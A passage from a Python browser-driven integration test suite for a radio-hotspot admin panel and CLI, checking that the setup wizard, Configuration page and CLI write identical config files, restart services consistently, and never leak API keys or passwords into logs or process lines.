          "gospot: this command uses the management API and needs the admin password: run it with sudo\n")
    history = stand.restarts()

    # 1. Configuration: Colour Code 1 -> 7, first on the page, then with the CLI.
    print("cli step: 1. Configuration Colour Code 1 -> 7: page, then gospot config set", flush=True)
    configuration()
    v.js("const s=document.querySelector('select[aria-label=\"dmrColorCode\"]'); s.value='7'; s.dispatchEvent(new Event('change',{bubbles:true}))")
    config_apply()
    by_page = stand.pair()
    host7 = host.replace(b"ColorCode=1\n", b"ColorCode=7\n")
    assert host7 != host
    same_pair("page Colour Code 1 -> 7", by_page, (host7, gw))
    history += RESTARTS
    equal("page Configuration restarts", stand.restarts(), history)
    restore()
    gospot("config", "set", "dmrColorCode=7")
    same_pair("CLI Colour Code 1 -> 7 equals the page", stand.pair(), by_page)
    history += RESTARTS
    equal("CLI Configuration restarts (same order as the page)", stand.restarts(), history)
    out, _ = gospot("--json", "config", "show", "dmrColorCode")
    equal("CLI reads the value back", [c["value"] for c in json.loads(out)["controls"]], ["7"])
    configuration()
    equal("the page shows the CLI's value", v.js("return document.querySelector('select[aria-label=\"dmrColorCode\"]').value"), "7")
    _, err = gospot("config", "set", "dmrColorCode=99", code=1)
    assert "422" in err, err
    same_pair("invalid CLI value writes nothing", stand.pair(), by_page)
    equal("invalid CLI value restarts nothing", stand.restarts(), history)

    # 2. Expert Quick Edit: MMDVMHost [DMR] ColorCode 1 -> 5.
    print("cli step: 2. Quick Edit [DMR] ColorCode 1 -> 5: page, then gospot expert set", flush=True)
    restore()
    cc = 'input[aria-label="DMR ColorCode"]'
    expert("expert-mmdvmhost", f"return document.querySelector('{cc}')?.value === '1'")
    v.type_into(cc, "5")
    v.click('form input[type=submit]')
    wait("Quick Edit save not acknowledged", lambda: v.js("return document.body.innerText.includes('Changes applied.')"))
    by_page = stand.pair()
    same_pair("page Quick Edit", by_page, (host.replace(b"ColorCode=1\n", b"ColorCode=5\n"), gw))
    history += ["mmdvmhost.service ok"]
    equal("page Quick Edit restarts", stand.restarts(), history)
    restore()
    gospot("expert", "set", "mmdvmhost", "DMR", "ColorCode=5")
    same_pair("CLI Quick Edit equals the page", stand.pair(), by_page)
    history += ["mmdvmhost.service ok"]
    equal("CLI Quick Edit restarts", stand.restarts(), history)
    gospot("expert", "set", "mmdvmhost", "DMR", "ColorCode=5")
    equal("CLI unchanged Quick Edit restarts nothing", stand.restarts(), history)

    # 3. API Keys: the same BrandMeister key, typed in the page or read by the CLI from stdin.
    print("cli step: 3. API Keys: page, then gospot keys set with the key on stdin", flush=True)
    expert("expert-full-apikeys", "return !!document.querySelector('[aria-label=\"BrandMeister API Key apikey\"]')")
    v.type_into('[aria-label="BrandMeister API Key apikey"]', jwt)
    v.js("document.querySelector('[aria-label=\"BrandMeister API Key apikey\"]').closest('form').querySelector('input[type=submit]').click()")
    wait("API key save not acknowledged", lambda: v.js("return document.body.innerText.includes('BrandMeister API Key saved.')"))
    key_page = stand.read("/etc/bmapi.key")
    mode_page = stand.exec("stat", "-c", "%U:%G %a", "/etc/bmapi.key").stdout
    equal("page key file", key_page.decode(), "[key]\napikey=" + jwt + "\n\n")
    stand.exec("rm", "-f", "/etc/bmapi.key")
    gospot("keys", "set", "bm", "key", "apikey", stdin=(jwt + "\n").encode())
    equal("CLI key file equals the page", stand.read("/etc/bmapi.key"), key_page)
    equal("CLI key owner and mode", stand.exec("stat", "-c", "%U:%G %a", "/etc/bmapi.key").stdout, mode_page)
    equal("API keys restart nothing", stand.restarts(), history)
    out, _ = gospot("keys", "show")
    assert "(set)" in out, out
    gospot("api", "/manage/api/expert/keys")
    gospot("--json", "api", "/manage/api/expert/keys")

    # 4. Guards: destructive commands need --yes; no service control route exists.
    print("cli step: 4. destructive commands without --yes and the service gap", flush=True)
    current = stand.pair()
    gospot("power", "reboot", code=2)
    gospot("factory-reset", code=2)
    gospot("restore", "/etc/hostname", code=2)
    _, err = gospot("service", "restart", "mmdvmhost", code=1)
    assert "no route" in err, err
    same_pair("guards write nothing", stand.pair(), current)
    equal("guards restart nothing", stand.restarts(), history)

    # 4a. Profiles (PROF-01): save, pin/unpin, update after a manual edit, delete;
    # none of them writes a radio file or restarts a service.
    print("cli step: 4a. gospot profiles save, pin, unpin, update, delete", flush=True)
    current = stand.pair()
    gospot("profiles", "save", "CLI profile", "--description", "from the CLI")
    gospot("profiles", "pin", "cli PROFILE")
    out, _ = gospot("--json", "profiles", "list")
    mine = [p for p in json.loads(out)["profiles"] if p["name"] == "CLI profile"]
    equal("CLI profile pinned and first", (len(mine), mine[0]["pinned"], json.loads(out)["profiles"][0]["name"]), (1, True, "CLI profile"))
    out, _ = gospot("profiles", "list")
    assert "pin" in out.split("\n")[1], out
    gospot("profiles", "unpin", "CLI profile")
    out, _ = gospot("profiles", "update", "CLI profile", "--yes")
    assert "updated" in out, out
    gospot("profiles", "delete", "CLI profile", "--yes")
    out, _ = gospot("--json", "profiles", "list")
    equal("CLI profile deleted", [p["name"] for p in json.loads(out)["profiles"]], [])
    same_pair("profile commands write no radio file", stand.pair(), current)
    equal("profile commands restart nothing", stand.restarts(), history)

    # 5. No secret in process arguments, environments or logs.
    stand.exec("touch", "/run/gospot-qa/stop-sampler")
    time.sleep(0.3)
    seen = stand.read("/run/gospot-qa/cmdlines")
    assert b"gospot-wizard cli keys set bm key apikey" in seen, "the sampler did not see the CLI"
    assert b"gospot-configure keys-write" in seen, "the sampler did not see the keys helper"
    for secret, what in ((jwt, "API key"), (password, "admin password")):
        if secret.encode() in seen:
            raise AssertionError(f"the {what} appeared in a process command line or environment")
        logs = stand.exec("sh", "-c", 'cat /tmp/gospot-wizard.log /tmp/gospot-panel.log; grep -rl -F "$1" /var/log /tmp || true',
                          "sh", secret).stdout
        if secret.encode() in logs:
            raise AssertionError(f"the {what} appeared in a log")
    stand.exec("rm", "-f", "/etc/bmapi.key", "/etc/dstar-radio.mmdvmhost", "/usr/local/bin/gospot")
    samples = seen.count(b"\n")
    print(f"PASS CLI: {len(ran)} gospot runs inside the stand; Configuration Colour Code 1 -> 7 and Quick Edit "
          "[DMR] ColorCode 1 -> 5 written by gospot are byte-identical to the page's result with the same restarts "
          "(DMRGateway then MMDVMHost; MMDVMHost), the page shows the CLI's value, an invalid value is 422 with no write; "
          "the BrandMeister key read from stdin gives the same /etc/bmapi.key bytes, owner and mode as the page; "
          "without sudo the management commands refuse with the unmasked \"run it with sudo\" message; power, factory-reset and restore refuse without --yes; "
          "service restart reports the missing API route; profiles save/pin/unpin/update/delete write and restart nothing; the key and the admin password never appeared in "
          f"{samples} sampled process command lines and environments, the CLI output or the logs", flush=True)


SETUP_CALL, SETUP_ID, SETUP_NAME = "G4QAS", "234123401", "Quinn"
SETUP_HOTSPOT, SETUP_ADMIN = "QaSetup-Hotspot-7", "QaSetup-Admin-9"
SETUP_MASTER = "192.0.2.41,passw0rd,62031,BM_2341_United_Kingdom"
SETUP_YSF = "00001,ZZ Parrot"
# Keeps the bodies and answers of every fetch of the page (Quick Setup and
# Configuration do not reload), so the posted forms can be compared and the
# answers searched for secrets.
FETCH_LOG = """window.qaLog = []; const f0 = window.fetch;
  window.fetch = async (...a) => { const o = a[1] || {}; const r = await f0(...a);
    const entry = {url: String(a[0]), method: o.method || 'GET', body: o.body || '', status: r.status, text: ''};
    window.qaLog.push(entry); r.clone().text().then(t => { entry.text = t; }); return r; };"""


def exercise_setup(v, stand, origin, original):
    """WIZ-01 Quick Setup: on a fresh state (factory configurations, no marker,
    then the marker gospot-radio seeds, the factory callsign and password) the
    admin page opens the wizard; its steps (station with the RadioID name,
    modem with the check, frequency, DMR with a BrandMeister master and Hotspot
    Security, YSF with a startup reflector, the password) end in one Apply, a
    profile and the new password. The same values typed into Configuration on
    the same fresh state post the same form and leave every file byte-for-byte
    the same. Secrets never reach the answers, the page, the logs or the
    profile. Then a new profile with Quick Setup is saved without Apply."""
    conf = stand_settings(stand)
    marker, other, share = conf["MARKER_MMDVMHOST"], conf["MARKER_DSTARREPEATER"], conf["RADIO_SHARE_DIR"]
    hosts_dir, profiles_dir = conf["GOSPOT_HOSTS_DIR"], conf["PROFILES_DIR"]
    admin_file = "/etc/gospot/wizard/admin-password"
    paths = sorted({v_ for k, v_ in conf.items() if k.startswith("CONF_")} | {marker, other, admin_file})
    shots = os.environ.get("SETUP_SCREENSHOTS")
    secrets = (SETUP_HOTSPOT, SETUP_ADMIN)

    def snapshot():
        out = {}
        for p in paths:
            out[p] = (stand.read(p), stand.exec("stat", "-c", "%U:%G %a", p).stdout.decode().strip()) if stand.exists(p) else None
        return out

    def restore(snap):
        for p, val in snap.items():
            if val is None:
                stand.exec("rm", "-f", p)
                continue
            data, st = val
            owner, mode = st.split()
            subprocess.run(["docker", "exec", "-i", "--user", "0", stand.name, "sh", "-c", 'cat >"$1"; chown "$2" "$1"; chmod "$3" "$1"',
                            "sh", p, owner, mode], input=data, check=True, timeout=15)

    def js_post(path, body):
        return v.command('/execute/async', {'script': """const [path, body, done] = arguments;
          fetch('/manage/api/configure').then(r => r.json()).then(s => fetch(path, {method: 'POST',
            headers: {'Content-Type': 'application/json', 'X-GoSpot-CSRF': s.csrf}, body: JSON.stringify(body)}))
          .then(async r => done([r.status, await r.text()]))""", 'args': [path, body]})

    def shot(name, mobile=False):
        if not shots:
            return
        width, height = (390, 844) if mobile else (1280, 900)
        v.cdp("Emulation.setDeviceMetricsOverride", {"width": width, "height": height, "deviceScaleFactor": 1, "mobile": mobile})
        time.sleep(0.8)
        if mobile:
            sizes = v.js("return [document.documentElement.clientWidth, Math.max(document.body.scrollWidth, document.documentElement.scrollWidth)]")
            equal(f"{name}: no horizontal scroll on a phone", sizes[1] <= sizes[0] + 1, True)
        full = v.js("return document.documentElement.scrollHeight")
        data = v.cdp("Page.captureScreenshot", {"format": "png", "captureBeyondViewport": True,
                                                "clip": {"x": 0, "y": 0, "width": width, "height": min(full, 2600), "scale": 1}})["data"]
        file = name + ("-mobile" if mobile else "") + ".png"
        Path(shots, file).write_bytes(base64.b64decode(data))
        print(f"saved {shots}/{file}", flush=True)
        v.cdp("Emulation.setDeviceMetricsOverride", {"width": 1280, "height": 900, "deviceScaleFactor": 1, "mobile": False})
        time.sleep(0.3)

    def shots_of(name):
        shot(name)
        shot(name, True)

    def step_is(step):
        wait(f"Quick Setup step {step}", lambda: v.js("return !!document.querySelector(arguments[0])", tid("setup-step-" + step)), timeout=15)

    def nxt():
        v.js("document.querySelector('[data-testid=setup-next]').click()")

    def choose(name, value):
        v.js("const s = document.querySelector(`[data-name=\"${arguments[0]}\"]`); s.value = arguments[1];"
             " s.dispatchEvent(new Event('change', {bubbles: true}))", name, value)

    def text_of_page():
        return v.js("return document.body.innerText")

    def no_secrets(stage, text):
        for s in secrets:
            if s in text:
                raise AssertionError(f"{stage}: a secret is shown")

    def posted_forms():
        log = v.js("return window.qaLog || []")
        forms = []
        for e in log:
            if e["method"] == "POST" and e["url"].endswith("/manage/api/configure"):
                body = json.loads(e["body"])
                if not body.get("preview") and not body.get("plan"):
                    forms.append(body["form"])
        return log, forms

    # 0. A fresh state: Factory Reset (every configuration from the packaged
    # gospot-defaults.zip), no controller marker, then the marker the gospot-radio
    # postinst seeds; the DMR host list, a YSF host and a RadioID list.
    print("setup step: 0. a fresh state: factory configurations, the seeded marker, factory callsign and password", flush=True)
    stand.exec("sh", "-c", f"mkdir -p /etc/gospot/wizard; rm -f {admin_file}; "
               "printf '#!/bin/sh\\necho \"$*\" >> /run/gospot-qa/systemd-run\\n' > /usr/bin/systemd-run; chmod 755 /usr/bin/systemd-run")
    status, body = js_post("/manage/api/configure/factory-reset", {"confirm": "RESET"})
    equal("factory reset", status, 200)
    stand.exec("rm", "-f", marker, other)
    stand.exec("sh", "-c", ": >/run/gospot-qa/empty-seed")
    seed = stand.exec("sh", "-c", f'umask 022; "{share}/seed-configs" /run/gospot-qa/empty-seed "{conf["RADIO_DEFAULTS_ZIP"]}" '
                      f'"{marker}" "{other}"').stdout.decode()
    equal("seed-configs output", seed, f"gospot-radio: created {marker} (MMDVMHost controller, no modem selected)\n")
    stand.exec("sh", "-c", 'mkdir -p "$1"; printf "%s" "$2" >"$1/DMR_Hosts.txt"; printf "%s" "$3" >"$1/DMRIds.dat"; '
               'chmod 644 "$1/DMR_Hosts.txt" "$1/DMRIds.dat"', "sh", hosts_dir, BM_HOSTS,
               f"RADIO_ID,CALLSIGN,FIRST_NAME\n{SETUP_ID},{SETUP_CALL},{SETUP_NAME}\n2341234,G4XYZ,Other\n")
    stand.exec("sh", "-c", f'rm -f "{profiles_dir}"/*.json /run/gospot-qa/enabled /run/gospot-qa/systemd-run')
    fresh = snapshot()
    host_ini = ini_sections(fresh[conf["CONF_MMDVMHOST"]][0].decode())
    equal("factory callsign", host_ini["General"]["Callsign"], "NOCALL")
    equal("factory modes off", [host_ini.get(m, {}).get("Enable") for m in ("DMR", "System Fusion")], ["0", "0"])
    equal("seeded marker", fresh[marker][0], b"[Modem]\nHardware=\n")
    history0 = stand.restarts()

    # 1. The admin page opens Quick Setup while the board is not set up.
    print("setup step: 1. the admin page opens Quick Setup on a board that is not set up", flush=True)
    v.js("try { localStorage.removeItem('gospot-setup-skip') } catch (e) {}")
    v.command("/url", {"url": origin + "/manage/#expert"})
    v.command("/url", {"url": origin + "/manage/"})
    wait("redirected to Quick Setup", lambda: v.js("return location.hash === '#setup' && !!document.querySelector('[data-testid=setup-step-station]')"), timeout=20)
    equal("first step: station", v.js("return document.getElementById('setup-step-title').innerText"), "Step 1 of 6: Station")
    equal("factory callsign cleared", v.js("return document.querySelector('[data-name=confCallsign]').value"), "")
    v.js(FETCH_LOG)
    # The callsign is checked before Next.
    nxt()
    wait("callsign required", lambda: "Enter your licensed callsign." in text_of_page())
    v.type_into('[data-name="confCallsign"]', "M1ABC")
    nxt()
    wait("factory callsign refused", lambda: "M1ABC is the factory callsign: enter your own." in text_of_page())
    v.type_into('[data-name="confCallsign"]', SETUP_CALL)
    v.type_into('[data-name="dmrId"]', SETUP_ID)
    wait("RadioID name shown", lambda: f"RadioID lists {SETUP_ID} as {SETUP_NAME}." in v.js("return document.querySelector('[data-testid=setup-dmr-name]').innerText"))
    shots_of("setup-1-station")
    same = snapshot()
    equal("typing writes nothing", same, fresh)
    nxt()

    # 2. Modem: grouped and searchable list, the port, Check modem (MMDVMHost not running: nothing started).
    print("setup step: 2. modem: the list, the port, Check modem without starting anything", flush=True)
    step_is("modem")
    groups = v.js("return [...document.querySelectorAll('[data-name=confHardware] optgroup')].map(g => g.label)")
    equal("modem groups", groups, ["Raspberry Pi hats (GPIO)", "USB modems", "Other modems and radios"])
    nxt()
    wait("modem required", lambda: "Choose your Radio/Modem Type" in text_of_page())
    v.type_into('#modem-search', "zumspot stick")
    wait("search filters", lambda: v.js("return [...document.querySelectorAll('[data-name=confHardware] option')].map(o => o.value).join(',')") == ",zumspotusb")
    choose("confHardware", "zumspotusb")
    wait("port shown", lambda: "Port: /dev/ttyACM0" in text_of_page())
    v.js("document.querySelector('[data-testid=setup-check-modem]').click()")
    wait("modem check answered", lambda: "MMDVMHost is not running yet" in v.js("return document.querySelector('[data-testid=setup-modem-result]').innerText"))
    equal("modem check starts nothing", stand.restarts(), history0)
    equal("modem step writes nothing", snapshot(), fresh)
    shots_of("setup-2-modem")
    nxt()

    # 3. Frequency: band check, duplex shows RX/TX at once with the 1 Hz warning, back to simplex.
    print("setup step: 3. frequency: band warning, duplex RX/TX preview with the 1 Hz warning, simplex", flush=True)
    step_is("frequency")
    v.type_into('[data-name="confFREQ"]', "500.000")
    wait("band warning", lambda: "outside the amateur bands" in text_of_page())
    v.js("document.querySelector('[data-name=trxMode][value=DUPLEX]').click()")
    wait("duplex RX/TX", lambda: v.js("return !!document.querySelector('[data-name=confFREQrx]') && !document.querySelector('[data-name=confFREQ]')"))
    wait("1 Hz warning", lambda: "1 Hz away from TX" in text_of_page())
    shots_of("setup-3-frequency-duplex")
    v.js("document.querySelector('[data-name=trxMode][value=SIMPLEX]').click()")
    wait("simplex again", lambda: v.js("return !!document.querySelector('[data-name=confFREQ]') && !document.querySelector('[data-name=confFREQrx]')"))
    v.type_into('[data-name="confFREQ"]', "433.450")
    wait("no warning", lambda: v.js("return document.querySelector('[data-testid=setup-frequency-warnings]').innerText.trim()") == "")
    shots_of("setup-3-frequency")
    equal("frequency step writes nothing", snapshot(), fresh)
    nxt()

    # 4. Modes: DMR and YSF; their steps follow.
    print("setup step: 4. modes: DMR and YSF add their steps", flush=True)
    step_is("modes")
    v.js("document.querySelector('[data-name=MMDVMModeDMR]').click()")
    v.js("document.querySelector('[data-name=MMDVMModeFUSION]').click()")
    wait("mode steps added", lambda: v.js("return [...document.querySelectorAll('[data-testid=setup-progress] li .t')].map(t => t.textContent)")
         == ["Station", "Modem", "Frequency", "Modes", "DMR", "YSF (System Fusion)", "Security", "Summary"])
    equal("steps done", v.js("return document.querySelectorAll('[data-testid=setup-progress] li.done').length"), 3)
    shots_of("setup-4-modes")
    nxt()

    # 5. DMR: a BrandMeister master shows Hotspot Security at once, highlighted until set (#32).
    print("setup step: 5. DMR: BrandMeister master and Hotspot Security (highlighted until set)", flush=True)
    step_is("mode-dmr")
    equal("no Hotspot Security before a BrandMeister master", v.js("return !!document.querySelector('[data-name=bmHSSecurity]')"), False)
    choose("dmrMasterHost", SETUP_MASTER)
    wait("Hotspot Security revealed", lambda: v.js("return !!document.querySelector('[data-name=bmHSSecurity]')"), timeout=10)
    equal("Hotspot Security highlighted", v.js("return document.querySelector('[data-name=bmHSSecurity]').closest('.field').classList.contains('attention')"), True)
    assert "Set your BrandMeister Hotspot Security password" in text_of_page()
    shots_of("setup-5-dmr")
    v.type_into('[data-name="bmHSSecurity"]', SETUP_HOTSPOT)
    wait("highlight gone", lambda: not v.js("return document.querySelector('[data-name=bmHSSecurity]').closest('.field').classList.contains('attention')"))
    no_secrets("DMR step", text_of_page())
    nxt()

    # 6. YSF: the startup reflector.
    print("setup step: 6. YSF: the startup reflector", flush=True)
    step_is("mode-ysf")
    choose("ysfStartupHost", SETUP_YSF)
    shots_of("setup-6-ysf")
    nxt()

    # 7. Security: the factory password must be replaced; the board's own rules check it.
    print("setup step: 7. security: the factory password must be changed", flush=True)
    step_is("security")
    equal("no Skip while the factory password is in use", v.js("return !!document.querySelector('[data-testid=setup-skip-step]')"), False)
    nxt()
    wait("password required", lambda: "still uses the factory password raspberry" in text_of_page())
    v.type_into('#setup-password', SETUP_ADMIN)
    v.type_into('#setup-password2', SETUP_ADMIN + "x")
    nxt()
    wait("mismatch refused", lambda: "The two passwords do not match." in text_of_page())
    v.type_into('#setup-password2', SETUP_ADMIN)
    shots_of("setup-7-security")
    nxt()

    # 8. Summary: the board's plan, masked; then one Apply, the profile and the password.
    print("setup step: 8. summary: the masked plan, Apply, profile and password", flush=True)
    step_is("summary")
    wait("plan shown", lambda: v.js("return !!document.querySelector('[data-testid=setup-plan-keys]')"), timeout=15)
    keys = v.js("return [...document.querySelectorAll('[data-testid=setup-plan-keys] li')].map(l => l.textContent)")
    for want in ("mmdvmhost [General] Callsign: NOCALL → G4QAS", "mmdvmhost [DMR] Enable: 0 → 1", "mmdvmhost [System Fusion] Enable: 0 → 1",
                 "mmdvmhost [DMR Network] Password: (not set) → ••••", f"mmdvmhost [General] Id: 123456 → {SETUP_ID}",
                 "mmdvmhost [Info] RXFrequency: 435000000 → 433450000"):
        assert want in keys, (want, keys)
    page = text_of_page()
    assert "Radio/Modem Type" in page and "the radio services restart" in page and "changed (applied last)" in page, page
    equal("suggested profile name", v.js("return document.querySelector('[data-name=profileName]').value"), "DMR+YSF 433.450")
    no_secrets("summary", page)
    equal("summary writes nothing", snapshot(), fresh)
    equal("summary restarts nothing", stand.restarts(), history0)
    shots_of("setup-8-summary")
    nxt()
    wait("Quick Setup done", lambda: v.js("return !!document.querySelector('[data-testid=setup-done]')"), timeout=40)
    done = v.js("return document.querySelector('[data-testid=setup-done]').innerText")
    _, setup_now = v.command('/execute/async', {'script': "const done = arguments[0]; fetch('/manage/api/setup').then(async r => done([r.status, await r.text()]))", 'args': []})
    setup_now = json.loads(setup_now)
    equal("set up after Apply", (setup_now["configured"], setup_now["reasons"], setup_now["callsign"], setup_now["modem"]),
          (True, [], SETUP_CALL, "zumspotusb"))
    for want in ("The board is set up.", "Profile “DMR+YSF 433.450” saved.", "Remote Access Password changed."):
        assert want in done, (want, done)
    card = v.js("return document.querySelector('[data-testid=apply-result]').innerText")
    assert "Your configuration has been applied." in card and re.search(r"Enabled at boot:\s*mmdvmhost", card), card
    shots_of("setup-9-done")
    wizard_files = snapshot()
    wizard_restarts = stand.restarts()[len(history0):]
    wizard_enabled = stand.read("/run/gospot-qa/enabled") if stand.exists("/run/gospot-qa/enabled") else b""
    log, forms = posted_forms()
    equal("Quick Setup posts: the configuration, then the password", (len(forms), sorted(forms[-1])), (2, ["adminPassword", "adminPasswordConfirm"]))
    wizard_form, wizard_pw = forms[0], forms[1]
    for e in log:
        no_secrets(f"answer of {e['method']} {e['url']}", e["text"])
    no_secrets("page after Apply", text_of_page())
    no_secrets("browser storage", v.js("return JSON.stringify(localStorage) + JSON.stringify(sessionStorage)"))
    equal("password form posted", wizard_pw, {"adminPassword": SETUP_ADMIN, "adminPasswordConfirm": SETUP_ADMIN})
    # Independent checks of the files.
    after = ini_sections(wizard_files[conf["CONF_MMDVMHOST"]][0].decode())
    equal("callsign written", after["General"]["Callsign"], SETUP_CALL)
    equal("DMR ID written", (after["General"]["Id"], after["DMR"]["Id"]), (SETUP_ID, SETUP_ID))
    equal("modes on", [after[m]["Enable"] for m in ("DMR", "DMR Network", "System Fusion", "System Fusion Network")], ["1"] * 4)
    equal("frequency", (after["Info"]["RXFrequency"], after["Info"]["TXFrequency"]), ("433450000", "433450000"))
    # MMDVMHost 218a017 reads the direct master from RemoteAddress/RemotePort,
    # the keys of the upstream defaults (Address/Port were the Pi-Star ones).
    equal("BrandMeister master", {k: after["DMR Network"].get(k) for k in ("Type", "RemoteAddress", "RemotePort", "Password")},
          {"Type": "Direct", "RemoteAddress": "192.0.2.41", "RemotePort": "62031", "Password": f'"{SETUP_HOTSPOT}"'})
    equal("modem port", (after["Modem"].get("Protocol"), after["Modem"].get("UARTPort")), ("uart", "/dev/ttyACM0"))
    equal("YSF startup", ini_sections(wizard_files[conf["CONF_YSFGATEWAY"]][0].decode())["Network"].get("Startup"), "ZZ Parrot")
    marker_ini = ini_sections(wizard_files[marker][0].decode())
    equal("marker", (marker_ini["Modem"]["Hardware"], marker_ini["BrandMeister"]["Password"]), ("zumspotusb", f'"{SETUP_HOTSPOT}"'))
    equal("password written", (wizard_files[admin_file][0], wizard_files[admin_file][1].split()[1]), (f"{SETUP_ADMIN}\n".encode(), "600"))
    equal("HTTPS service restart scheduled", stand.read("/run/gospot-qa/systemd-run"),
          b"--quiet --collect --on-active=2 /usr/bin/systemctl restart gospot-wizard.service\n")
    equal("radio restarted once", wizard_restarts, ["dmrgateway.service ok", "mmdvmhost.service ok"])
    equal("MMDVMHost enabled at boot (#30)", wizard_enabled, b"mmdvmhost.service\n")
    for name in stand.exec("sh", "-c", f'ls "{profiles_dir}"').stdout.decode().split():
        no_secrets("stored profile", stand.read(f"{profiles_dir}/{name}").decode())
    status, body = v.command('/execute/async', {'script': "const done = arguments[0]; fetch('/manage/api/profiles').then(async r => done([r.status, await r.text()]))", 'args': []})
    profiles = json.loads(body)["profiles"]
    equal("profile saved", [(p["name"], p["modes"], p["frequency"]) for p in profiles], [("DMR+YSF 433.450", ["DMR", "FUSION"], "433.450000 MHz")])
    for log_file in ("/tmp/gospot-wizard.log", "/tmp/gospot-panel.log"):
        if stand.exists(log_file):
            no_secrets(log_file, stand.read(log_file).decode(errors="replace"))
    # The admin page no longer opens the wizard and shows no setup banner.
    v.command("/url", {"url": origin + "/manage/"})
    wait("admin page", lambda: v.js("return !!document.getElementById('sysInfo')"), timeout=15)
    time.sleep(1)
    equal("set up: no redirect", v.js("return location.hash"), "")
    equal("set up: no banner", v.js("return !!document.querySelector('[data-testid=admin-setup-banner]')"), False)

    # 9. The same values through Configuration on the same fresh state.
    print("setup step: 9. the same values through Configuration: the same form, byte-identical files", flush=True)
    restore(fresh)
    stand.exec("rm", "-f", "/run/gospot-qa/enabled", "/run/gospot-qa/systemd-run")
    equal("fresh state restored", snapshot(), fresh)
    history1 = stand.restarts()
    v.command("/url", {"url": origin + "/manage/#expert"})
    v.command("/url", {"url": origin + "/manage/#configuration"})
    wait("configuration did not load", lambda: v.js("return document.querySelectorAll('.section h2').length > 3"), timeout=20)
    wait("setup banner on Configuration", lambda: v.js("return !!document.querySelector('[data-testid=setup-banner]')"))
    equal("banner links to Quick Setup", v.js("return document.querySelector('[data-testid=setup-banner] a').getAttribute('href')"), "/manage/#setup")
    v.js(FETCH_LOG)

    def cfg_choose(label, value):
        v.js("const s=document.querySelector(`select[aria-label=\"${arguments[0]}\"]`); s.value=arguments[1];"
             "s.dispatchEvent(new Event('change',{bubbles:true}))", label, value)

    v.type_into('input[aria-label="confCallsign"]', SETUP_CALL)
    cfg_choose("confHardware", "zumspotusb")
    v.type_into('input[aria-label="confFREQ"]', "433.450")
    v.js("document.getElementById('toggle-MMDVMModeDMR').click()")
    wait("DMR ID row revealed", lambda: v.js("return !!document.querySelector('input[aria-label=\"dmrId\"]')"), timeout=10)
    v.js("document.getElementById('toggle-MMDVMModeFUSION').click()")
    wait("YSF section revealed", lambda: v.js("return !!document.querySelector('select[aria-label=\"ysfStartupHost\"]')"), timeout=10)
    v.type_into('input[aria-label="dmrId"]', SETUP_ID)
    cfg_choose("dmrMasterHost", SETUP_MASTER)
    wait("Hotspot Security revealed", lambda: v.js("return !!document.querySelector('input[aria-label=\"bmHSSecurity\"]')"), timeout=10)
    v.type_into('input[aria-label="bmHSSecurity"]', SETUP_HOTSPOT)
    cfg_choose("ysfStartupHost", SETUP_YSF)
    click_apply(v)
    wait_applied(v, timeout=40)
    v.type_into('input[aria-label="Password"]', SETUP_ADMIN)
    v.type_into('input[aria-label="Confirm Password"]', SETUP_ADMIN)
    v.js("window.qaSameDocument = 1; [...document.querySelectorAll('input[type=button]')].find(b => b.value === 'Set Password').click()")
    wait_applied(v, timeout=20)
    _, cforms = posted_forms()
    equal("Configuration posts", len(cforms), 2)
    if cforms[0] != wizard_form:
        diff = {k: (wizard_form.get(k), cforms[0].get(k)) for k in set(wizard_form) | set(cforms[0]) if wizard_form.get(k) != cforms[0].get(k)}
        raise AssertionError(f"Quick Setup and Configuration posted different forms: {sorted(diff)}")
    equal("same password form", cforms[1], wizard_pw)
    config_files = snapshot()
    # The one value that is random by design: a factory ircDDBGateway file has
    # no valid ccsHost, and every Apply that completes it picks one of the
    # three CCS hosts at random (the classic load spreading). Both runs must
    # have picked one of them; everything else must be byte-for-byte equal.
    # (With CCS off, as in the upstream defaults, the stored "CCS704  " stays.)
    ccs = re.compile(rb"^ccsHost=CCS70[124] *$", re.M)
    for snap in (wizard_files, config_files):
        irc = conf["CONF_IRCDDBGATEWAY"]
        if snap[irc]:
            equal("ccsHost picked", len(ccs.findall(snap[irc][0])), 1)
            snap[irc] = (ccs.sub(b"ccsHost=<random CCS>", snap[irc][0]), snap[irc][1])
    for p in paths:
        if config_files[p] != wizard_files[p]:
            import difflib
            mask = lambda t: t.replace(SETUP_HOTSPOT, "<hotspot>").replace(SETUP_ADMIN, "<admin>").splitlines()
            a = mask(wizard_files[p][0].decode(errors="replace")) if wizard_files[p] else []
            b = mask(config_files[p][0].decode(errors="replace")) if config_files[p] else []
            print("\n".join(difflib.unified_diff(a, b, "quick-setup", "configuration", lineterm="")), flush=True)
            print("stat:", wizard_files[p] and wizard_files[p][1], config_files[p] and config_files[p][1], flush=True)
            raise AssertionError(f"{p}: Quick Setup and Configuration differ "
                                 f"({config_files[p] and sha256(config_files[p][0]).hexdigest()} vs {wizard_files[p] and sha256(wizard_files[p][0]).hexdigest()})")
    equal("Configuration restarts", stand.restarts()[len(history1):], wizard_restarts)
    equal("Configuration enables", stand.read("/run/gospot-qa/enabled"), wizard_enabled)

    # 10. A new profile with Quick Setup: from Profiles, frequency and modes, saved without Apply.
    print("setup step: 10. a new profile with Quick Setup, saved without Apply", flush=True)
    before = snapshot()
    history2 = stand.restarts()
    v.command("/url", {"url": origin + "/manage/#profiles"})
    wait("Profiles", lambda: v.js("return !!document.querySelector('[data-testid=profile-quick-setup]')"), timeout=15)
    v.js("document.querySelector('[data-testid=profile-quick-setup]').click()")
    step_is("frequency")
    equal("new profile starts at the frequency", v.js("return document.getElementById('setup-step-title').innerText"), "Step 1 of 5: Frequency")
    equal("starts from the current frequency", v.js("return document.querySelector('[data-name=confFREQ]').value"), "433.450000")
    v.type_into('[data-name="confFREQ"]', "438.800")
    shots_of("setup-profile-1-frequency")
    nxt()
    step_is("modes")
    v.js("document.querySelector('[data-name=MMDVMModeDMR]').click()")
    wait("DMR step removed", lambda: v.js("return [...document.querySelectorAll('[data-testid=setup-progress] li')].length") == 4)
    nxt()
    step_is("mode-ysf")
    nxt()
    step_is("summary")
    wait("plan shown", lambda: v.js("return !!document.querySelector('[data-testid=setup-plan-keys]')"), timeout=15)
    equal("profile name", v.js("return document.querySelector('[data-name=profileName]').value"), "YSF 438.800")
    equal("save without Apply by default", v.js("return document.querySelector('[data-name=applyNow]').checked"), False)
    shots_of("setup-profile-2-summary")
    nxt()
    wait("profile saved", lambda: v.js("return !!document.querySelector('[data-testid=setup-done]')"), timeout=20)
    assert "Profile “YSF 438.800” saved." in v.js("return document.querySelector('[data-testid=setup-done]').innerText")
    equal("saving a profile writes no file", snapshot(), before)
    equal("saving a profile restarts nothing", stand.restarts(), history2)
